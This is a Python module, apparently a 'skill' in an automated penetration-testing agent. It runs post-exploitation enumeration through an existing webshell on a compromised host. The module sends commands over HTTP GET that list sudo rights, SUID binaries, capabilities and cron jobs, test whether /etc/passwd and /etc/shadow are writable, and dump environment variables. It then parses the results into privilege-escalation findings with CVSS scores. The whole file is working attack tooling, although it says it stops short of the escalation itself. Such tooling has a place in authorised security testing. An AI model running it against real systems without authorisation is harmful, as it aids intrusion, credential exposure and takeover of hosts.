#!/usr/bin/env python3
"""
Privilege-escalation enumeration over an existing webshell.

Runs read-only enumeration commands through the webshell and turns the output
into privesc candidates (sudo NOPASSWD, SUID, capabilities, cron, writable
passwd). It never performs the escalation itself.
"""
from __future__ import annotations

import re
from typing import Any, Dict, List, Optional
from urllib.parse import quote

from ..planner import Context, Skill
from ..protocol import Result

COMMANDS: List[Dict[str, Any]] = [
    {"label": "identity", "cmd": "id; uname -a", "cvss": None},
    {"label": "sudo", "cmd": "sudo -l 2>&1", "cvss": {"vector": "CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H"}},
    {"label": "suid", "cmd": "find / -xdev -perm -4000 -type f 2>/dev/null | head -n 25; echo ---CAPS---; getcap -r / 2>/dev/null | head -n 25", "cvss": {"vector": "CVSS:3.1/AV:L/AC:H/PR:L/UI:N/S:U/C:H/I:H/A:H"}},
    {"label": "cron", "cmd": "cat /etc/crontab 2>/dev/null; ls -la /etc/cron.d /etc/cron.daily 2>/dev/null | head -n 25", "cvss": None},
    {"label": "passwd", "cmd": "test -w /etc/passwd && echo PASSWD_WRITABLE; test -w /etc/shadow && echo SHADOW_WRITABLE; ls -la /etc/passwd /etc/shadow 2>/dev/null", "cvss": {"vector": "CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H"}},
    {"label": "env", "cmd": "env | sort | head -n 40", "cvss": None},
]

SUID_INTERESTING = re.compile(r"/(sudo|passwd|mount|find|vim|nano|less|more|awk|perl|python[0-9.]*|bash|sh|cp|mv|tar|zip|gcc|xxd|nmap|env)$")


class PrivescSkill(Skill):
    name = "privesc_enum"
    description = "Enumerate local privesc vectors over the webshell."
    max_steps = 10

    def __init__(self):
        self._i = 0

    def propose(self, ctx: Context) -> Optional[Dict[str, Any]]:
        shell = ctx.fact("webshell_url")
        if not shell or self._i >= len(COMMANDS):
            return None
        cmd = COMMANDS[self._i]["cmd"]
        url = shell + quote(cmd)
        return {"tool": "http_get", "target": url, "params": {"url": url}}

    def observe(self, ctx: Context, result: Result) -> None:
        if result.status == "success":
            text = result.data.get("text", "") or ""
            label = COMMANDS[self._i]["label"]
            findings: Dict[str, Any] = {}
            if label == "sudo" and "NOPASSWD" in text:
                findings["sudo_nopasswd"] = [ln.strip() for ln in text.splitlines() if "NOPASSWD" in ln][:5]
            if label == "suid":
                suids = [ln.strip() for ln in text.split("---CAPS---")[0].splitlines() if SUID_INTERESTING.search(ln.strip())]
                caps = [ln.strip() for ln in text.split("---CAPS---")[1].splitlines() if "=" in ln] if "---CAPS---" in text else []
                if suids:
                    findings["interesting_suid"] = suids[:10]
                if caps:
                    findings["capabilities"] = caps[:10]
            if label == "passwd" and ("PASSWD_WRITABLE" in text or "SHADOW_WRITABLE" in text):
                findings["writable_auth_file"] = [ln for ln in text.splitlines() if "WRITABLE" in ln]
            if findings:
                ctx.set_fact(f"privesc_{label}", findings, source=self.name)
                meta = COMMANDS[self._i].get("cvss")
                ctx.validator.add(
                    title=f"privesc: {label} vector",
                    evidence=str(findings)[:1200],
                    proof_level=2,
                    cvss=meta,
                )
        self._i += 1

    def done(self, ctx: Context) -> bool:
        return self._i >= len(COMMANDS) or not ctx.fact("webshell_url")
